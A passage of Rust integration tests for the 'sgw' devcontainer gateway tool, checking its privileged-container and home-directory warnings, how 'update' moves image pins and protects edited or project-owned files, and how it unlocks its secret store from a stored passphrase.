    let s = section(&stdout);
    assert!(s.contains(&format!("WARN: {warning}")), "{s}");
    assert!(!s.contains("FAIL"), "{s}");
    assert_eq!(stdout.matches(warning).count(), 1, "{stdout}");
    // verify exits as it would without the warning
    let warned = run("verify", &priv_).status.code();
    let plain_run = run("verify", &[("FAKE_PRIVILEGED", "false")]).status.code();
    assert_eq!(warned, plain_run);
    // in Japanese, through the same key
    let (_, stderr) = text(&run(
        "check",
        &[("FAKE_PRIVILEGED", "true"), ("SEKIMORE_LANG", "ja")],
    ));
    assert!(
        stderr.contains("警告: dev は Docker Engine の上で privileged で動いている")
            && stderr.contains("#768"),
        "{stderr}"
    );

    // Docker Engine, dev not privileged: nothing said, the item passes
    // (another project's dev, privileged, is never asked)
    let (_, stderr) = text(&run("check", &[("FAKE_PRIVILEGED", "false")]));
    assert!(!stderr.contains(warning), "{stderr}");
    let (stdout, _) = text(&run("verify", &[("FAKE_PRIVILEGED", "false")]));
    assert!(
        stdout.lines().any(|l| l == format!("OK   {title}")),
        "{stdout}"
    );
    assert!(!log(&f).contains("Privileged}} otherdev"), "{}", log(&f));

    // Docker Desktop (a Mac), dev privileged: no new warning; the item is skipped
    let mac = [("FAKE_PRIVILEGED", "true"), ("SGW_TEST_DESKTOP_MAC", "1")];
    let (_, stderr) = text(&run("check", &mac));
    assert!(!stderr.contains(warning), "{stderr}");
    let (stdout, _) = text(&run("verify", &mac));
    let s = section(&stdout);
    assert!(
        s.contains("SKIP") && s.contains("macOS: dev's root is inside a VM, not this Mac"),
        "{s}"
    );
    assert!(!s.contains("WARN") && !s.contains("OK"), "{s}");

    // a docker that does not answer: no warning made up of it
    let down = [("FAKE_PRIVILEGED", "true"), ("FAKE_DOCKER_DOWN", "1")];
    let (stdout, stderr) = text(&run("check", &down));
    assert!(
        !stderr.contains(warning) && !stdout.contains(warning),
        "{stderr}"
    );
    let (stdout, stderr) = text(&run("verify", &down));
    assert!(
        !stderr.contains(warning) && !stdout.contains(warning),
        "{stdout}\n{stderr}"
    );
    // said as a skip with both lookups' errors
    let s = section(&stdout);
    assert!(
        s.starts_with("SKIP")
            && s.contains("the dev containers could not be listed")
            && s.contains("the compose could not be read"),
        "{s}"
    );

    // an exited dev that ran privileged warns, whatever its compose files say now
    let plain = r#"{"services":{"dev":{"image":"d"},"sekimore-gw":{"image":"g"}}}"#;
    let exited = [
        ("FAKE_DEV_ROWS", "dev1:exited"),
        ("FAKE_PRIVILEGED_IDS", "dev1"),
        ("FAKE_COMPOSE_JSON", plain),
    ];
    let (_, stderr) = text(&run("check", &exited));
    assert_eq!(stderr.matches(warning).count(), 1, "{stderr}");
    let s = section(&text(&run("verify", &exited)).0);
    assert!(s.contains(&format!("WARN: {warning}")), "{s}");

    // two running dev containers: each is asked, one privileged is enough
    let two = [("FAKE_DEV_ROWS", "dev1:running dev2:running")];
    let (_, stderr) = text(&run("check", &[two[0], ("FAKE_PRIVILEGED_IDS", "dev2")]));
    assert_eq!(stderr.matches(warning).count(), 1, "{stderr}");
    let (stdout, _) = text(&run("verify", &two));
    assert!(
        stdout.lines().any(|l| l == format!("OK   {title}")),
        "{stdout}"
    );
    // one of them unreadable and the other not privileged: not known, said as several
    let s = section(&text(&run("verify", &[two[0], ("FAKE_INSPECT_FAILS", "dev1")])).0);
    assert!(
        s.starts_with("SKIP") && s.contains("several dev containers (2)") && s.contains("dev1"),
        "{s}"
    );

    // no dev container at all: the stack's compose, privileged or not
    let compose =
        r#"{"services":{"dev":{"image":"d","privileged":true},"sekimore-gw":{"image":"g"}}}"#;
    let stopped = [("FAKE_NO_DEV", "1"), ("FAKE_COMPOSE_JSON", compose)];
    let (_, stderr) = text(&run("check", &stopped));
    assert_eq!(stderr.matches(warning).count(), 1, "{stderr}");
    let s = section(&text(&run("verify", &stopped)).0);
    assert!(s.contains(&format!("WARN: {warning}")), "{s}");
    let (_, stderr) = text(&run(
        "check",
        &[("FAKE_NO_DEV", "1"), ("FAKE_COMPOSE_JSON", plain)],
    ));
    assert!(!stderr.contains(warning), "{stderr}");
}

/// #800: `sgw verify` has an item for it: OK when sgw is root's, a warning (not a failure)
/// when it is in the home.
#[test]
fn verify_warns_when_sgw_is_in_the_home() {
    let title =
        "host: sgw and the programs it runs are where the dev container cannot replace them (#800)";
    let f = fixture();
    let out = sgw(&f, &["verify"]).output().unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(
        stdout.lines().any(|l| l == format!("OK   {title}")),
        "{stdout}"
    );
    let home = f._tmp.path().join("home");
    let exe = home.join(".local/bin/sgw");
    std::fs::create_dir_all(exe.parent().unwrap()).unwrap();
    write_executable(&exe, b"#!/bin/sh\n");
    let out = sgw(&f, &["verify"])
        .env("HOME", &home)
        .env("SGW_TEST_EXE", &exe)
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    let at = stdout
        .find(&format!("== {title}"))
        .unwrap_or_else(|| panic!("{stdout}"));
    let section = &stdout[at..];
    let section = &section[..section.find("\n\n").unwrap_or(section.len())];
    assert!(section.contains("WARN: WARNING: this sgw"), "{section}");
    assert!(section.contains("is in the home directory"), "{section}");
    assert!(!section.contains("FAIL"), "a warning: {section}");
}

// ---- #300: a template that changed only in its pin ----

/// #741: a file of sgw's that a project edited (most edited the Dockerfile) is never overwritten
/// unasked: `update` names it and where its change goes, `--apply` stops with nothing written,
/// and `--force` overwrites it. A file that differs only in its pins, the Debian or what an older
/// sgw recorded is not an edit, and is rewritten.
#[test]
fn an_edited_file_of_sgw_s_stops_the_apply_until_it_is_moved_or_forced() {
    let f = fixture();
    let dir = f._tmp.path().join("pin");
    let out = sgw(&f, &["init", dir.to_str().unwrap()]).output().unwrap();
    assert!(out.status.success());
    let version = env!("CARGO_PKG_VERSION");
    // what the previous version's template was: this one with the pin set back
    let dockerfile = dir.join(".devcontainer/Dockerfile");
    let as_written = std::fs::read_to_string(&dockerfile).unwrap();
    let previous = as_written.replace(
        &format!("sgw-devcontainer-base:{version}"),
        "sgw-devcontainer-base:0.2.40",
    );
    assert_ne!(previous, as_written, "the template carries the pin");
    record(&dir, ".devcontainer/Dockerfile", &sha(&previous));
    legacy_toml(&dir, "0.2.40");
    // only the pin: sgw's, rewritten
    std::fs::write(&dockerfile, &previous).unwrap();
    let out = sgw(&f, &["update", "--offline"])
        .current_dir(&dir)
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    let line = |stdout: &str, file: &str| {
        stdout
            .lines()
            .find(|l| l.trim_start().starts_with(file))
            .unwrap_or_else(|| panic!("no {file} line in {stdout}"))
            .to_string()
    };
    assert!(
        line(&stdout, ".devcontainer/Dockerfile").contains("rewritten"),
        "{stdout}"
    );
    // edited since: named, with where the change goes
    std::fs::write(&dockerfile, format!("{previous}\n# mine: build deps\n")).unwrap();
    let compose = dir.join(".devcontainer/docker-compose.yml");
    let compose_before = std::fs::read_to_string(&compose).unwrap();
    std::fs::write(&compose, format!("{compose_before}# mine\n")).unwrap();
    let out = sgw(&f, &["update", "--offline"])
        .current_dir(&dir)
        .output()
        .unwrap();
    assert!(out.status.success());
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(
        line(&stdout, ".devcontainer/Dockerfile")
            .contains("edited — sgw rewrites this file now: move your change to .devcontainer/Dockerfile.local"),
        "{stdout}"
    );
    assert!(
        line(&stdout, ".devcontainer/docker-compose.yml")
            .contains("move your change to .devcontainer/compose.local.yml"),
        "{stdout}"
    );
    assert!(stdout.contains("ARG SGW_BASE"), "{stdout}");
    assert!(
        stdout.contains("sgw update --migrate shows what it would move")
            && stdout.contains("then sgw update --apply --force"),
        "{stdout}"
    );
    assert!(!stdout.contains("sgw-new"), "{stdout}");
    assert!(
        !stdout.contains("To apply:"),
        "an apply would stop: {stdout}"
    );
    // --apply: stops, and nothing is written, the pins and sgw.toml included
    let toml_before = std::fs::read_to_string(dir.join("sgw.toml")).unwrap();
    let pins_before = every_pin(&dir);
    let out = sgw(&f, &["update", "--apply", "--yes", "--offline"])
        .current_dir(&dir)
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert_eq!(out.status.code(), Some(1), "{stdout}{stderr}");
    assert!(
        stderr.contains(".devcontainer/Dockerfile: copy it to .devcontainer/Dockerfile.local"),
        "{stderr}"
    );
    assert!(stderr.contains("Nothing was changed."), "{stderr}");
    assert!(
        std::fs::read_to_string(&dockerfile)
            .unwrap()
            .contains("# mine: build deps"),
        "the edit stays"
    );
    assert_eq!(
        std::fs::read_to_string(dir.join("sgw.toml")).unwrap(),
        toml_before
    );
    assert_eq!(every_pin(&dir), pins_before);
    assert!(!dir.join(".devcontainer/Dockerfile.sgw-new").exists());
    assert!(
        !log(&f).contains("--force-recreate"),
        "nothing was recreated"
    );
    // --force: this version's files, and the record of them
    let out = sgw(&f, &["update", "--apply", "--yes", "--offline", "--force"])
        .current_dir(&dir)
        .output()
        .unwrap();
    let (stdout, stderr) = text(&out);
    assert!(out.status.success(), "{stdout}{stderr}");
    assert!(
        stdout.contains("edited — overwritten (--force)"),
        "{stdout}"
    );
    assert_eq!(std::fs::read_to_string(&dockerfile).unwrap(), as_written);
    assert_eq!(std::fs::read_to_string(&compose).unwrap(), compose_before);
    let out = sgw(&f, &["update", "--offline"])
        .current_dir(&dir)
        .output()
        .unwrap();
    assert!(String::from_utf8_lossy(&out.stdout).contains("Everything is up to date."));
}

/// #645: every pin of the gateway's image and the base's in the project's files, as `(file, tag)`.
fn every_pin(dir: &Path) -> Vec<(String, String)> {
    fn walk(dir: &Path, out: &mut Vec<PathBuf>) {
        for e in std::fs::read_dir(dir).unwrap() {
            let p = e.unwrap().path();
            if p.is_dir() {
                walk(&p, out);
            } else {
                out.push(p);
            }
        }
    }
    let mut files = Vec::new();
    walk(dir, &mut files);
    let mut pins = Vec::new();
    for file in files {
        let Ok(text) = std::fs::read_to_string(&file) else {
            continue;
        };
        for image in [
            "ghcr.io/amakata/sekimore-gw:",
            "ghcr.io/amakata/sgw-devcontainer-base:",
        ] {
            for (i, _) in text.match_indices(image) {
                let tag: String = text[i + image.len()..]
                    .chars()
                    .take_while(|c| c.is_ascii_alphanumeric() || *c == '.' || *c == '-')
                    .collect();
                pins.push((file.display().to_string(), tag));
            }
        }
    }
    pins
}

/// The sha sgw.toml records for `path`.
fn recorded(dir: &Path, path: &str) -> String {
    let toml = std::fs::read_to_string(dir.join("sgw.toml")).unwrap();
    let line = toml
        .lines()
        .find(|l| l.starts_with(&format!("\"{path}\" = ")))
        .unwrap_or_else(|| panic!("{path} not in {toml}"));
    line.rsplit('"').nth(1).unwrap().to_string()
}

/// #645: a project an older sgw wrote, unedited, whose template changed only in its pins: every
/// file is overwritten — the forge sidecar's docker-compose.relay.yml too — every pin is this
/// version, and sgw.toml records what is on disk.
#[test]
fn an_unedited_project_moves_every_pin_and_records_what_is_on_disk() {
    let f = fixture();
    let version = env!("CARGO_PKG_VERSION");
    let (a, b, _, _) = own_version();
    let old = format!("{a}.{b}.0-alpha.1");
    let dir = project_at(&f, "unedited", &old);
    let files = [
        ".devcontainer/docker-compose.yml",
        ".devcontainer/docker-compose.relay.yml",
        ".devcontainer/Dockerfile",
    ];
    let relay = dir.join(".devcontainer/docker-compose.relay.yml");
    let text = std::fs::read_to_string(&relay).unwrap();
    assert!(text.contains(&format!("sekimore-gw:{version}")), "{text}");
    std::fs::write(
        &relay,
        text.replace(
            &format!("sekimore-gw:{version}"),
            &format!("sekimore-gw:{old}"),
        ),
    )
    .unwrap();
    // as the older sgw wrote them: recorded == current
    for file in files {
        record(
            &dir,
            file,
            &sha(&std::fs::read_to_string(dir.join(file)).unwrap()),
        );
    }

    let out = sgw(&f, &["update", "--offline"])
        .current_dir(&dir)
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    for file in files {
        let line = stdout
            .lines()
            .find(|l| l.contains(&format!("{file} ")))
            .unwrap_or_else(|| panic!("no {file} line in {stdout}"));
        assert!(line.contains("changes"), "{line}");
    }

    let out = sgw(&f, &["update", "--apply", "--yes", "--offline"])
        .current_dir(&dir)
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let pins = every_pin(&dir);
    assert!(pins.len() >= 3, "{pins:?}");
    for (file, tag) in &pins {
        assert_eq!(tag, version, "{file}");
    }
    for file in files {
        assert_eq!(
            recorded(&dir, file),
            sha(&std::fs::read_to_string(dir.join(file)).unwrap()),
            "{file}"
        );
    }
    let out = sgw(&f, &["update", "--offline"])
        .current_dir(&dir)
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(stdout.contains("Everything is up to date."), "{stdout}");
}

/// #645: what an sgw before the fix left: the gateway moved, the sidecar's pin not, and sgw.toml
/// recording this version's template for it. The next `--apply` moves the sidecar.
#[test]
fn a_sidecar_left_behind_is_moved_by_the_next_apply() {
    let f = fixture();
    let version = env!("CARGO_PKG_VERSION");
    let dir = f._tmp.path().join("behind");
    assert!(sgw(&f, &["init", dir.to_str().unwrap()])
        .output()
        .unwrap()
        .status
        .success());
    let relay = dir.join(".devcontainer/docker-compose.relay.yml");
    let text = std::fs::read_to_string(&relay).unwrap();
    std::fs::write(
        &relay,
        text.replace(
            &format!("sekimore-gw:{version}"),
            "sekimore-gw:0.3.0-alpha.11",
        ),
    )
    .unwrap();

    let out = sgw(&f, &["update", "--offline"])
        .current_dir(&dir)
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(!stdout.contains("Everything is up to date."), "{stdout}");
    let line = stdout
        .lines()
        .find(|l| l.contains(".devcontainer/docker-compose.relay.yml"))
        .unwrap_or_else(|| panic!("no relay line in {stdout}"));
    assert!(line.contains("rewritten"), "{line}");

    let out = sgw(&f, &["update", "--apply", "--yes", "--offline"])
        .current_dir(&dir)
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(
        stdout.contains(&format!(
            "sidecars: 0.3.0-alpha.11 → {version} (.devcontainer/docker-compose.relay.yml)"
        )),
        "{stdout}"
    );
    for (file, tag) in every_pin(&dir) {
        assert_eq!(tag, version, "{file}");
    }
    assert_eq!(
        recorded(&dir, ".devcontainer/docker-compose.relay.yml"),
        sha(&std::fs::read_to_string(&relay).unwrap())
    );
    let out = sgw(&f, &["update", "--offline"])
        .current_dir(&dir)
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(stdout.contains("Everything is up to date."), "{stdout}");
}

/// #645: `sgw check` and `sgw verify` say when the sidecars are pinned off the gateway, and that
/// `sgw update --apply` is what moves them (a recreate starts what the files pin).
#[test]
fn a_sidecar_pinned_off_the_gateway_says_so() {
    let version = env!("CARGO_PKG_VERSION");
    let f = fixture();
    let dc = f.project.join(".devcontainer");
    std::fs::write(
        dc.join("docker-compose.yml"),
        format!("services:\n  sekimore-gw:\n    image: ghcr.io/amakata/sekimore-gw:{version}\n"),
    )
    .unwrap();
    std::fs::write(
        dc.join("docker-compose.relay.yml"),
        "services:\n  sekimore-github:\n    image: ghcr.io/amakata/sekimore-gw:0.0.1\n",
    )
    .unwrap();
    let said = format!(
        "docker-compose.relay.yml pins the sidecars at 0.0.1, docker-compose.yml the gateway at {version}: run sgw update --apply"
    );
    let out = sgw(&f, &["check"]).output().unwrap();
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert!(stderr.lines().any(|l| l == said), "{stderr}");
    let out = sgw(&f, &["verify"]).output().unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert_eq!(out.status.code(), Some(1), "{stdout}");
    let line = format!("❌ FAIL: {said} on the host");
    assert!(
        stdout.lines().any(|l| l == line),
        "missing {line} in {stdout}"
    );
}

/// #507: `init --debian trixie` writes the template with the base on `<version>-trixie` and
/// nothing else different — the same files, the same sgw.toml — and the project is then current.
/// Without the option the template is written as it always was; an unknown Debian is refused.
#[test]
fn init_on_trixie_differs_from_the_plain_template_only_in_the_base_tag() {
    let f = fixture();
    let version = env!("CARGO_PKG_VERSION");
    let plain = f._tmp.path().join("plain");
    let trixie = f._tmp.path().join("trixie");
    let out = sgw(&f, &["init", plain.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(out.status.success());
    assert!(
        !String::from_utf8_lossy(&out.stdout).contains("sgw-devcontainer-base"),
        "the plain init says what it always said"
    );
    let out = sgw(
        &f,
        &["init", "--debian", "trixie", trixie.to_str().unwrap()],
    )
    .output()
    .unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(
        stdout.contains(&format!("sgw-devcontainer-base:{version}-trixie")),
        "{stdout}"
    );
    let template = Path::new(env!("CARGO_MANIFEST_DIR")).join("templates/devcontainer");
    let read = |d: &Path, p: &str| std::fs::read_to_string(d.join(p)).unwrap();
    for p in [
        ".devcontainer/devcontainer.json",
        ".devcontainer/compose.local.yml",
        ".devcontainer/scripts/post-create.sh",
        ".devcontainer/config/config.yml",
        "sgw.toml",
    ] {
        // #776: the project's name is each directory's own
        assert_eq!(
            read(&plain, p),
            read(&trixie, p).replace("    name: \"trixie\"\n", "    name: \"plain\"\n"),
            "{p}"
        );
    }
    // #741: the base for a Dockerfile.local (SGW_BASE) is on the same Debian
    let compose = ".devcontainer/docker-compose.yml";
    assert_eq!(
        read(&trixie, compose),
        read(&plain, compose).replace(
            &format!("sgw-devcontainer-base:{version}\n"),
            &format!("sgw-devcontainer-base:{version}-trixie\n")
        )
    );
    assert!(read(&trixie, compose).contains(&format!(
        "SGW_BASE: ghcr.io/amakata/sgw-devcontainer-base:{version}-trixie\n"
    )));
    let df = ".devcontainer/Dockerfile";
    assert_eq!(
        read(&plain, df),
        read(&template, df),
        "plain: the template byte for byte"
    );
    assert_eq!(
        read(&trixie, df),
        read(&template, df).replace(
            &format!("sgw-devcontainer-base:{version}\n"),
            &format!("sgw-devcontainer-base:{version}-trixie\n")
        )
    );
    assert_ne!(read(&trixie, df), read(&plain, df));
    let out = sgw(&f, &["update", "--offline"])
        .current_dir(&trixie)
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(stdout.contains("Everything is up to date."), "{stdout}");
    assert!(
        stdout.contains(&format!("{version}-trixie")),
        "the table shows the Debian: {stdout}"
    );
    let other = f._tmp.path().join("bullseye");
    let out = sgw(
        &f,
        &["init", "--debian", "bullseye", other.to_str().unwrap()],
    )
    .output()
    .unwrap();
    assert!(!out.status.success());
    assert!(!other.join(".devcontainer").exists());
}

/// #507: `update` moves a base pin to the new version on the Debian it names — `-trixie` stays
/// `-trixie`, `-bookworm` stays `-bookworm`, the plain tag stays plain — and a Dockerfile it
/// replaces (as an older sgw wrote it) is written for that same Debian.
#[test]
fn update_keeps_the_debian_a_project_is_on() {
    let version = env!("CARGO_PKG_VERSION");
    for (debian, suffix) in [
        (None, ""),
        (Some("trixie"), "-trixie"),
        (Some("bookworm"), "-bookworm"),
    ] {
        let f = fixture();
        let dir = f._tmp.path().join("deb");
        let mut args = vec!["init"];
        if let Some(d) = debian {
            args.extend(["--debian", d]);
        }
        args.push(dir.to_str().unwrap());
        assert!(sgw(&f, &args).output().unwrap().status.success());
        let dockerfile = dir.join(".devcontainer/Dockerfile");
        let as_init = std::fs::read_to_string(&dockerfile).unwrap();
        let old_pin = format!("sgw-devcontainer-base:0.2.80{suffix}");
        let new_pin = format!("sgw-devcontainer-base:{version}{suffix}");
        assert!(as_init.contains(&format!("{new_pin}\n")), "{as_init}");

        // the pin alone behind: moved, on the same Debian
        std::fs::write(&dockerfile, as_init.replace(&new_pin, &old_pin)).unwrap();
        let out = sgw(&f, &["update", "--offline"])
            .current_dir(&dir)
            .output()
            .unwrap();
        let stdout = String::from_utf8_lossy(&out.stdout);
        let base_row: Vec<&str> = stdout
            .lines()
            .find(|l| l.starts_with("base "))
            .unwrap_or_else(|| panic!("no base row in {stdout}"))
            .split_whitespace()
            .take(3)
            .collect();
        let (old_tag, new_tag) = (format!("0.2.80{suffix}"), format!("{version}{suffix}"));
        assert_eq!(
            base_row,
            ["base", old_tag.as_str(), new_tag.as_str()],
            "{stdout}"
        );
        let out = sgw(&f, &["update", "--apply", "--offline", "--yes"])
            .current_dir(&dir)
            .output()
            .unwrap();
        let stdout = String::from_utf8_lossy(&out.stdout);
        assert!(
            out.status.success(),
            "{stdout}{}",
            String::from_utf8_lossy(&out.stderr)
        );
        assert!(
            stdout.contains(&format!("base: 0.2.80{suffix} → {version}{suffix}")),
            "{stdout}"
        );
        assert_eq!(std::fs::read_to_string(&dockerfile).unwrap(), as_init);

        // a Dockerfile as an older sgw wrote it, on this Debian: replaced, on this Debian
        let older = format!("FROM ghcr.io/amakata/{old_pin}\n# an older template\n");
        std::fs::write(&dockerfile, &older).unwrap();
        record(
            &dir,
            ".devcontainer/Dockerfile",
            &sha("FROM ghcr.io/amakata/sgw-devcontainer-base:0.2.80\n# an older template\n"),
        );
        let out = sgw(&f, &["update", "--apply", "--offline", "--yes"])
            .current_dir(&dir)
            .output()
            .unwrap();
        let stdout = String::from_utf8_lossy(&out.stdout);
        assert!(
            stdout.contains("wrote .devcontainer/Dockerfile\n"),
            "{suffix}: {stdout}"
        );
        assert_eq!(
            std::fs::read_to_string(&dockerfile).unwrap(),
            as_init,
            "{suffix}"
        );
        let out = sgw(&f, &["update", "--offline"])
            .current_dir(&dir)
            .output()
            .unwrap();
        assert!(String::from_utf8_lossy(&out.stdout).contains("Everything is up to date."));
    }
}

/// #507: a person moves a project to Debian 13 by adding `-trixie` to its FROM line. That is not
/// an edit of the template: the Dockerfile is still "same", and the project is current.
#[test]
fn choosing_trixie_by_hand_is_not_an_edit_of_the_template() {
    let f = fixture();
    let version = env!("CARGO_PKG_VERSION");
    let dir = f._tmp.path().join("switch");
    assert!(sgw(&f, &["init", dir.to_str().unwrap()])
        .output()
        .unwrap()
        .status
        .success());
    let dockerfile = dir.join(".devcontainer/Dockerfile");
    let text = std::fs::read_to_string(&dockerfile).unwrap();
    std::fs::write(
        &dockerfile,
        text.replace(
            &format!("sgw-devcontainer-base:{version}\n"),
            &format!("sgw-devcontainer-base:{version}-trixie\n"),
        ),
    )
    .unwrap();
    let out = sgw(&f, &["update", "--offline"])
        .current_dir(&dir)
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    let line = |stdout: &str, file: &str| {
        stdout
            .lines()
            .find(|l| l.trim_start().starts_with(file))
            .unwrap_or_else(|| panic!("no {file} line in {stdout}"))
            .to_string()
    };
    assert!(
        line(&stdout, ".devcontainer/Dockerfile").ends_with("same"),
        "{stdout}"
    );
    // #741: the compose file's SGW_BASE follows the Debian the FROM line names
    assert!(
        line(&stdout, ".devcontainer/docker-compose.yml").contains("rewritten"),
        "{stdout}"
    );
    let out = sgw(&f, &["update", "--apply", "--offline"])
        .current_dir(&dir)
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(
        std::fs::read_to_string(dir.join(".devcontainer/docker-compose.yml"))
            .unwrap()
            .contains(&format!("sgw-devcontainer-base:{version}-trixie\n")),
    );
    let out = sgw(&f, &["update", "--offline"])
        .current_dir(&dir)
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(stdout.contains("Everything is up to date."), "{stdout}");
}

/// The project's `config.yml` holds the permission list, the repositories and the allowlist:
/// losing it cuts the agent off from GitHub. `update` never writes it — not even with `--force`,
/// which overwrites every other template file the project edited. The template of the same
/// content is `config.sample.yml` beside it, which `update` does keep current.
#[test]
fn update_never_writes_the_projects_config_yml_not_even_forced() {
    let f = fixture();
    let dir = f._tmp.path().join("cfg");
    let out = sgw(&f, &["init", dir.to_str().unwrap()]).output().unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let config = dir.join(".devcontainer/config/config.yml");
    let mine = "# the project's own settings\nname: mine\nallow_domains:\n  - example.com\n";
    std::fs::write(&config, mine).unwrap();
    // the worst case for the old code: sgw.toml records a sha that is neither the file's nor
    // this version's, so config.yml would be a Conflict and --force would overwrite it
    record(&dir, ".devcontainer/config/config.yml", &sha("older\n"));
    let out = sgw(&f, &["update", "--apply", "--offline", "--yes", "--force"])
        .current_dir(&dir)
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    assert_eq!(
        std::fs::read_to_string(&config).unwrap(),
        mine,
        "the project's config.yml must survive --force"
    );
    assert!(
        !dir.join(".devcontainer/config/config.yml.sgw-new").exists(),
        "no .sgw-new either: the sample is the file to diff against"
    );
}

/// Every project that predates the split has `config.yml` and no `config.sample.yml`, and an
/// `sgw.toml` that records a sha for `config.yml`. The first `update` writes the sample, and
/// `sgw.toml` records the sample in its place: the project's own file was never the template's,
/// so a sha for it read as changed for ever.
#[test]
fn a_project_from_before_the_split_gains_the_sample_and_keeps_its_config() {
    let f = fixture();
    let dir = f._tmp.path().join("pre");
    let out = sgw(&f, &["init", dir.to_str().unwrap()]).output().unwrap();
    assert!(out.status.success());
    // wind the project back to the shape an older sgw left: no sample, and sgw.toml records
    // config.yml with the sha of what that sgw wrote there
    let sample = dir.join(".devcontainer/config/config.sample.yml");
    let menu = std::fs::read_to_string(&sample).unwrap();
    std::fs::remove_file(&sample).unwrap();
    let config = dir.join(".devcontainer/config/config.yml");
    let mine = "# the project's own settings\nname: mine\n";
    std::fs::write(&config, mine).unwrap();
    let toml = dir.join("sgw.toml");
    let text = std::fs::read_to_string(&toml).unwrap().replace(
        ".devcontainer/config/config.sample.yml",
        ".devcontainer/config/config.yml",
    );
    std::fs::write(&toml, &text).unwrap();

    let out = sgw(&f, &["update", "--offline"])
        .current_dir(&dir)
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(
        stdout.lines().any(|l| l
            .trim_start()
            .starts_with(".devcontainer/config/config.sample.yml")
            && l.contains("new")),
        "the sample is announced as new: {stdout}"
    );
    assert!(!stdout.contains("Everything is up to date."), "{stdout}");

    let out = sgw(&f, &["update", "--apply", "--offline", "--yes"])
        .current_dir(&dir)
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(
        stdout.contains("wrote .devcontainer/config/config.sample.yml"),
        "{stdout}"
    );
    // and the note says which two files to diff
    assert!(
        stdout.contains(".devcontainer/config/config.sample.yml is this version's whole menu"),
        "{stdout}"
    );
    assert_eq!(
        std::fs::read_to_string(&sample).unwrap(),
        menu,
        "the sample is this version's menu"
    );
    assert_eq!(
        std::fs::read_to_string(&config).unwrap(),
        mine,
        "the project's own file is untouched"
    );
    // sgw.toml records the sample, and the stale config.yml key is gone
    let text = std::fs::read_to_string(&toml).unwrap();
    assert!(
        text.contains("\".devcontainer/config/config.sample.yml\" = \""),
        "{text}"
    );
    assert!(
        !text.contains("\".devcontainer/config/config.yml\" = \""),
        "the stale record drops out: {text}"
    );
    // a second run has nothing left to do
    let out = sgw(&f, &["update", "--offline"])
        .current_dir(&dir)
        .output()
        .unwrap();
    assert!(
        String::from_utf8_lossy(&out.stdout).contains("Everything is up to date."),
        "{}",
        String::from_utf8_lossy(&out.stdout)
    );
}

// ---- #362: unlock on the spot ----

fn stored_passphrase(f: &Fixture) -> PathBuf {
    let dir = f.project.join("secrets");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(dir.join("proj.passphrase"), "correct horse\n").unwrap();
    dir
}

fn position(log: &str, needle: &str) -> usize {
    log.find(needle)
        .unwrap_or_else(|| panic!("no {needle:?} in {log}"))
}

#[test]
fn restart_opens_a_locked_store_from_the_stored_passphrase() {
    let f = fixture();
    let out = sgw(&f, &["restart"])
        .env("FAKE_STORE", "locked")
        .env("SGW_PASSPHRASE_DIR", stored_passphrase(&f))
        .output()
        .unwrap();
    assert!(out.status.success());
    let log = log(&f);
    let restarted = position(&log, "restart cid123\n");
    let asked = position(&log, " sekimore-relay store-status\n");
    let unlocked = position(&log, "exec -i cid123 sekimore-relay unlock --stdin\n");
    assert!(restarted < asked && asked < unlocked, "{log}");
    assert!(log.contains("STDIN: correct horse\n"), "{log}");
}

#[test]
fn restart_without_a_passphrase_or_a_terminal_names_the_command_and_does_not_wait() {
    let f = fixture();
    let out = sgw(&f, &["restart"])
        .env("FAKE_STORE", "locked")
        .env("SGW_PASSPHRASE_DIR", f.project.join("nowhere"))
        .output()
        .unwrap();
    assert!(out.status.success());
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(stdout.contains("sgw unlock"), "{stdout}");
    assert!(!log(&f).contains(" sekimore-relay unlock"), "{}", log(&f));
}

#[test]
fn a_store_command_on_an_unlocked_store_goes_straight_through() {
    let f = fixture();
    let out = sgw(&f, &["whoami"]).output().unwrap();
    assert!(out.status.success());
    let log = log(&f);
    assert!(log.contains(" sekimore-relay whoami\n"), "{log}");
    assert!(!log.contains(" sekimore-relay unlock"), "{log}");
}

#[test]
fn a_store_command_on_a_locked_store_opens_it_first() {
    let f = fixture();
    let out = sgw(&f, &["var", "list"])
        .env("FAKE_STORE", "locked")
        .env("SGW_PASSPHRASE_DIR", stored_passphrase(&f))
        .output()
        .unwrap();
    assert!(out.status.success());
    let log = log(&f);
    let unlocked = position(&log, " sekimore-relay unlock --stdin\n");
    let ran = position(&log, " sekimore-relay var list\n");
    assert!(unlocked < ran, "{log}");
}

#[test]
